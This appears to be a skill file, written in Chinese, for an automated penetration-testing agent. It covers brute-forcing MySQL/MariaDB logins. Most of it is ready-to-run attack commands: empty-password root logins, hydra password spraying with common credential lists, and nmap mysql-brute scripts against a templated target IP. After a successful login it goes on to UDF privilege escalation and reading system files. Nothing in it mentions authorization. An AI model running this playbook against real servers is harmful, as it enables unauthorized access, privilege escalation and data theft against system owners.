---
name: mysql_weak_password
description: 在nmap发现目标3306端口开放且服务为MySQL/MariaDB后，检测空口令并进行弱口令爆破
---

# MySQL 弱口令爆破

## 功能

检测MySQL/MariaDB服务是否存在弱口令、空口令或未授权访问。

## 平台兼容性

| 平台 | 兼容性 | 工具 |
|------|--------|------|
| Linux | ✅ 原生支持 | hydra, nmap, mysql-client |
| Windows | ✅ 支持 | hydra(WSL), nmap |
| macOS | ✅ 原生支持 | hydra, mysql |

## 漏洞信息

- **默认端口**: 3306
- **常见账号**: `root`, `mysql`, `admin`, `user`
- **常见密码**: `root`, `123456`, `password`, `mysql`, `admin`, `toor`
- **空口令风险**: `root` 用户无密码的情况

## 前置条件

- 目标 3306 端口开放
- 服务识别为 MySQL/MariaDB

## 使用步骤

### 步骤 1: 空口令/未授权检测

```bash
# 尝试无密码登录root
mysql -h {target_ip} -u root -e "SELECT 1"
mysql -h {target_ip} -u root -p"" -e "SHOW DATABASES;"
```

### 步骤 2: Hydra 弱口令爆破

```bash
# 常见账号弱口令
hydra -l root -P passwords.txt mysql://{target_ip}

# 多账号
hydra -L mysql_users.txt -P passwords.txt mysql://{target_ip}
```

### 步骤 3: Nmap 脚本检测

```bash
nmap -p3306 --script mysql-empty-password,mysql-brute {target_ip}
```

## 输出格式

```
[3306][mysql] host: 192.168.1.100   login: root   password: admin123
```

## 成功标志

- MySQL客户端成功连接并返回查询结果
- Hydra 输出 `[3306][mysql] host: ... login: ... password: ...`
- Nmap 发现空密码

## 验证成功后动作

1. 登录MySQL: `mysql -h {target_ip} -u root -p{password}`
2. 查看数据库: `SHOW DATABASES;`
3. 尝试 UDF 提权或读取系统文件

## 关联 Skill

- `nmap_fast`: 发现3306端口
- `redis_unauth_exploit`: 同类型数据库未授权
